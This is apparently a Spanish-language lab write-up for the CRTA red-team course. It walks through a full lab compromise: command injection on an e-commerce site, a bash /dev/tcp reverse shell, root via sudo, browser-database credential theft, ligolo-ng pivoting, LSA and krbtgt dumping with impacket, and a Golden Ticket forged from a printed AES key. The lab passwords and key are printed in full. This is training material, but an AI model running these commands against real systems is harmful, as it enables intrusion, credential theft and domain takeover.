# (CRTA) Red Team Analyst - Lab

## Scope

| FIeld             | Value           |
| ----------------- | --------------- |
| VPN IP Range      | 10.10.200.0/24  |
| External IP Range | 192.168.80.0/24 |
| Internal IP Range | 192.168.98.0/24 |

## Escaneo de red

Primero se debe realizar un escaneo de red para averiguar que direcciones IPv4 pertenecen a esta, de este modo, las tendremos identificadas.

```sh
sudo nmap -sn 192.168.80.0/24 -oN direcciones_IP_red1.txt
```

<figure><img src="../../.gitbook/assets/image (353).png" alt=""><figcaption></figcaption></figure>

A continuación procederemos a realizar un escaneo de puertos de cada dirección IPv4 de la red, para tal de ver que puertos tienen aviertos.

```sh
sudo nmap -sSVC -p- --min-rate 5000 -n -Pn 192.168.80.10 -vvv -oN escaneo_IP1.txt
```

<figure><img src="../../.gitbook/assets/image (354).png" alt=""><figcaption></figcaption></figure>

Vemos que tiene una web corriendo por el puerto 80. Así que vamos a enumerarla.

## Enumeración web (puerto 80)

Para tal de enumerarla, vamos a abrir la web en el navegador.

<figure><img src="../../.gitbook/assets/image (355).png" alt=""><figcaption></figcaption></figure>

Vemos que se trata de un E-commerce. Tras no poder ver nada más, vamos a crearnos una cuenta para tal de poder enumerarlo desde dentro.

<figure><img src="../../.gitbook/assets/image (356).png" alt=""><figcaption></figcaption></figure>

Vemos que hay un panel de búsqueda, podríamos intentar una SQLI. Pero no resulta exitosa. Pero vemos que nos pide un correo para la newsletter. Lo interceptaremos con burp y lo mandaremos al repeter.

<figure><img src="../../.gitbook/assets/image (357).png" alt=""><figcaption></figcaption></figure>



Vemos que no parece nada, pero tras probar varios payloads, vemos que es vulnerable a un OS Command Execution.

<figure><img src="../../.gitbook/assets/image (358).png" alt=""><figcaption></figcaption></figure>

Vemos que es vulnerable, ahora solo nos quedaría lanzar una reverse shell.

## Intrusión

```sh
bash -c 'exec bash -i &>/dev/tcp/10.10.200.162/6969 <&1'
```

```sh
nc -lnvp 6969
```

<figure><img src="../../.gitbook/assets/image (359).png" alt=""><figcaption></figcaption></figure>

Tras ver que se queda colgado, vamos a verificar que hemos recibido la petición.

<figure><img src="../../.gitbook/assets/image (360).png" alt=""><figcaption></figcaption></figure>

El próximo paso será realizar un tratamiento de la TTY para tal de tener más comodidad.

## Escalada de privilegios

Vemos que tenemos un archivo llamado `config.php` con credenciales de una base de datos.

```sh
cat config.php
```

<figure><img src="../../.gitbook/assets/image (361).png" alt=""><figcaption></figcaption></figure>

A continuación nos meteremos en la base de datos para tal de enumerarla y sacar información.

```sh
mysql -u root -p
password: Web!@#$%
```

Tras enumerarla por completo no resulta exitoso. Decido enumerar el archivo `/etc/passwd` para ver si ha contenido sensible expuesto.

```sh
cat /etc/passwd | grep "/bin/bash"
```

<figure><img src="../../.gitbook/assets/image (363).png" alt=""><figcaption></figcaption></figure>

Vemos que nos muestra una especie de contraseña para el usuario `privilege`. Vamos a iniciar sesión por ssh para tal de tener un terminal más cómodo.

```sh
ssh privilege@192.168.80.10
```

<figure><img src="../../.gitbook/assets/image (364).png" alt=""><figcaption></figcaption></figure>

Vemos a ver si podemos elevar privilegios de sudo con este usuario.

```sh
sudo -l
```

<figure><img src="../../.gitbook/assets/image (365).png" alt=""><figcaption></figcaption></figure>

Vemos que podemos ejecutar todo y elevar directamente nuestros privilegios a `root`.

```sh
sudo su
```

<figure><img src="../../.gitbook/assets/image (366).png" alt=""><figcaption></figcaption></figure>

## Extracción de datos sensibles

Tras estar enumerando el sistema, vemos que en el directerio `/home/privilege/.mozilla/firefox/b2rri1qd.default-release` hay archivos de bases de datos.

```sh
ls -la | grep "sqlite"
```

<figure><img src="../../.gitbook/assets/image (270).png" alt=""><figcaption></figcaption></figure>

Tras estar enumerando todas las bases de datos he encontrado unas posibles credenciales de la máquina que debemos saltar.

```sh
sqlite places.sqlite
```

<figure><img src="../../.gitbook/assets/image (271).png" alt=""><figcaption></figcaption></figure>

```sh
.tables
```

<figure><img src="../../.gitbook/assets/image (272).png" alt=""><figcaption></figcaption></figure>

```
select * from moz_bookmarks;
```

<figure><img src="../../.gitbook/assets/image (273).png" alt=""><figcaption></figcaption></figure>

## Pivoting (Ligolo-ng)

### Descarga de requerimentos

#### Agent file

```sh
sudo wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_agent_0.4.3_Linux_64bit.tar.gz
```

#### Proxy file

```sh
sudo wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_proxy_0.4.3_Linux_64bit.tar.gz
```

### Descomprimir y cambiar nombres

```sh
tar -xvf ligolo-ng_agent_0.4.3_Linux_64bit.tar.gz
```

```sh
tar -xvf ligolo-ng_proxy_0.4.3_Linux_64bit.tar.gz
```

```sh
sudo mv proxy lin-proxy
```

```sh
sudo mv agent lin-agent
```

<figure><img src="../../.gitbook/assets/image (367).png" alt=""><figcaption></figcaption></figure>

### Generación de interfaz de red para el tunneling

```sh
sudo ip tuntap add user cibaism mode tun ligolo
```

```sh
sudo ip link set ligolo up
```

<figure><img src="../../.gitbook/assets/image (368).png" alt=""><figcaption></figcaption></figure>

### Ejecutar el proxy en mi máquina local

```sh
./lin-proxy -selfcert -laddr 0.0.0.0:443
```

<figure><img src="../../.gitbook/assets/image (369).png" alt=""><figcaption></figcaption></figure>

A continuación compartimos el agente a la máquina linux que hemos comprometido.

```sh
python3 -m http.server 80
```

<figure><img src="../../.gitbook/assets/image (370).png" alt=""><figcaption></figcaption></figure>

```sh
wget http://10.10.200.162/lin-agent
```

<figure><img src="../../.gitbook/assets/image (371).png" alt=""><figcaption></figcaption></figure>

A continuación le damos permisos de ejecución.

```sh
chmod +x lin-agent
```

### Ejecutar el agente del proxy en la máquina comprometida

```sh
./lin-agent -connect 10.10.200.162:443 -ignore-cert
```

<figure><img src="../../.gitbook/assets/image (372).png" alt=""><figcaption></figcaption></figure>

Ahora revisamos que se ha establecido la comunicación entre las dos máquinas.

<figure><img src="../../.gitbook/assets/image (373).png" alt=""><figcaption></figcaption></figure>

En la máquina target, ejecutarmemos el siguiente comando para establecer un route entre redes.

```sh
ip route
```

<figure><img src="../../.gitbook/assets/image (374).png" alt=""><figcaption></figcaption></figure>

A continuación en nuestra máquina ejecutaremos el siguiente comando.

<figure><img src="../../.gitbook/assets/image (377).png" alt=""><figcaption></figcaption></figure>

```sh
sudo ip route add 192.168.98.0/24 dev ligolo
```

```sh
ip route
```

<figure><img src="../../.gitbook/assets/image (268).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (269).png" alt=""><figcaption></figcaption></figure>

## Escaneo de la segunda red

A continuación relizaremos un escaneo de la segunda red para tal de ver los endpoints que podemos atacar.

```sh
sudo nmap -sn 192.168.98.0/24 -oN direcciones_IP_red2.txt
```

## Enumeración de la segunda red

A continuación identificamos  guardamos todos los hosts en un archivo para tal de probar las credenciales encontradas en el archivo de base de datos.

```sh
netexec smb direcciones_ip_red2.txt -u 'john' -p 'User1@#$%6'
```

<figure><img src="../../.gitbook/assets/image (379).png" alt=""><figcaption></figcaption></figure>

Podemos observer que la máquina 192.168.98.30 está corriendo un DC (Domain Controller) y que las credenciales son válidas. A continuación probaremos si podemos acceder por el protocolo `winrm`.

```sh
netexec winrm 192.168.98.30 -u 'john' -p 'User1@#$%6'
```

<figure><img src="../../.gitbook/assets/image (380).png" alt=""><figcaption></figcaption></figure>

Vemos que las credenciales son válidas así que podemos acceder al sistema.

## Intrusión del Domain Controller (DC de la red 2)&#x20;

A continuación procederemos a autentificarnos.

```sh
evil-winrm -i 192.168.98.30 -u 'john' -p 'User1@#$%6'
```

<figure><img src="../../.gitbook/assets/image (381).png" alt=""><figcaption></figcaption></figure>

## Elevación de privilegios del DC

A continuación, extraeremos todos los usuarios que han iniciado sesión en el dominio y veremos si podemos extraer alguna de sus credenciales.

```
netexec smb 192.168.98.30 -u 'john' -p 'User1@#$%6' --loggedon-users
```

<figure><img src="../../.gitbook/assets/image (382).png" alt=""><figcaption></figcaption></figure>

Vamos a ver si podemos dumear sus credenciales o su hash.

```sh
netexec smb 192.168.98.30 -u 'john' -p 'User1@#$%6' --lsa
```

<figure><img src="../../.gitbook/assets/image (383).png" alt=""><figcaption></figcaption></figure>

Vemos que nos da unas credenciales. Vamos a verificar que las credenciales funcionan.

```sh
netexec smb 192.168.98.30 -u 'corpmngr' -p 'User4&*&*'
```

<figure><img src="../../.gitbook/assets/image (384).png" alt=""><figcaption></figcaption></figure>

Observamos que no podemos ganarnos una shell con esta, pero es una máquina del domino. Por lo tanto vamos a averiguar a que máquina del dominio podemos acceder.

```sh
netexec smb direcciones_ip_red2.txt -u 'corpmngr' -p 'User4&*&*'
```

<figure><img src="../../.gitbook/assets/image (385).png" alt=""><figcaption></figcaption></figure>

Vamos a ver si podemos dumear sus credenciales o su hash.&#x20;

<pre class="language-sh"><code class="lang-sh"><strong>impacket-secretsdump -debug child/corpmngr:'User4&#x26;*&#x26;*'@cdc.child.warfare.corp
</strong></code></pre>

<figure><img src="../../.gitbook/assets/image (386).png" alt=""><figcaption></figcaption></figure>

<pre class="language-sh"><code class="lang-sh"><strong>impacket-secretsdump -debug child/corpmngr:'User4&#x26;*&#x26;*'@cdc.child.warfare.corp -just-dc-user 'child\krbtgt'
</strong></code></pre>

<figure><img src="../../.gitbook/assets/image (387).png" alt=""><figcaption></figcaption></figure>

Ahora podemos extraer el SID.

```sh
impacket-lookupsid child/corpmngr:'User4&*&*'@192.168.98.120
```

<figure><img src="../../.gitbook/assets/image (389).png" alt=""><figcaption></figcaption></figure>

```sh
impacket-lookupsid child/corpmngr:'User4&*&*'@192.168.98.2
```

<figure><img src="../../.gitbook/assets/image (390).png" alt=""><figcaption></figcaption></figure>

Al obterner los SID, podemos relizar el atacke de Golden Ticket.

```sh
impacket-ticketer -domain child.warfaer.corp -aesKey ad8c273289e4c511b4363c43c08f9a5aff06f8fe002c10ab1031da11152611b2 -domain-sid S-1-5-21-3754860944-83624914-1883974761 -groups 516 -user-id 1106 -extra-sid S-1-5-21-3375883379-808943238-3239386119,S-1-5-9 'corpmngr'
```

<figure><img src="../../.gitbook/assets/image (391).png" alt=""><figcaption></figcaption></figure>

A continuación, decararemos una variable de entorno con el archivo que a soltado.

```sh
export KRB5CCNAME=corpmngr.ccache
```

<figure><img src="../../.gitbook/assets/image (392).png" alt=""><figcaption></figcaption></figure>

Finalmente realizaremos la elevación al DC.

```
getST.py -spn 'CIFS/dc01.warfare.corp' -k -no-pass child.warfare.corp/corpmngr -debug
```

